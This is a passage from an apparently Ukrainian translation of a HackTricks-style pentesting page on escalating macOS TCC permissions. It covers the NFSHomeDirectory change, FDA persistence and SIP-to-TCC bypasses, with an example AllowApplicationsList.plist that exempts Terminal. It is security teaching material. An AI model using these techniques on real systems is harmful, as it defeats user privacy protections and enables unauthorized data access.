### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File до FDA

**`kTCCServiceSystemPolicySysAdminFiles`** дає змогу **змінити** атрибут **`NFSHomeDirectory`** користувача, який змінює його домашню теку, а отже, дає змогу **обійти TCC**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>База даних TCC користувача до FDA

Отримавши **дозвіл на запис** до бази даних **TCC користувача**, ви **не можете** надати собі дозвіл **`FDA`** — його можна надати лише через системну базу даних.

Але ви **можете** надати собі **`Automation rights to Finder`** і скористатися попереднім методом для підвищення привілеїв до FDA\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**Від FDA до дозволів TCC**

Назва **Full Disk Access** у TCC — **`kTCCServiceSystemPolicyAllFiles`**

Не думаю, що це справжнє підвищення привілеїв, але про всяк випадок, якщо вам це знадобиться: якщо ви контролюєте програму з FDA, ви можете **змінити базу даних TCC користувачів і надати собі будь-який доступ**. Це може бути корисним методом закріплення доступу на випадок, якщо ви втратите дозволи FDA.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**Обхід SIP для обходу TCC**

Системна **база даних TCC** захищена **SIP**, тому змінювати її **зможуть лише процеси із зазначеними entitlements**. Отже, якщо зловмисник знайде спосіб **обійти SIP** для **файлу** (тобто зможе змінити файл, доступ до якого обмежено SIP), він зможе:

- **Зняти захист** із бази даних TCC і надати собі всі дозволи TCC. Наприклад, він може скористатися будь-яким із цих файлів:
  - Системна база даних TCC
  - REG.db
  - MDMOverrides.plist

Однак є ще один спосіб використати цей **обхід SIP для обходу TCC**: файл `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` містить список дозволених застосунків, яким потрібен виняток із TCC. Отже, якщо зловмисник зможе **зняти захист SIP** із цього файлу й додати до нього **власний застосунок**, цей застосунок зможе обходити TCC.\
Наприклад, щоб додати Terminal:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>Обходи TCC


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Детальний розгляд TCC.db у macOS — блог Rainforest QA](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command — скрипт для відстеження com.apple.macl (Gist від brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [Відстеження com.apple.macl і робота з ним](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [Обхід захисту приватності користувачів macOS TCC: випадково й навмисно](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Зміна домашнього каталогу й обхід TCC, також відомий як CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [SQL-інʼєкція в TCC: і чому вона (ймовірно) не становила загрози безпеці (цього разу)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Розташування та отримання TCC.db у macOS](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Налаштування App Sandbox у macOS](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Право доступу до камери](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Параметри профілю керування пристроями Privacy Preferences Policy Control для пристроїв Apple](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Аналіз проникнення в macOS: від приманки до компрометації](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
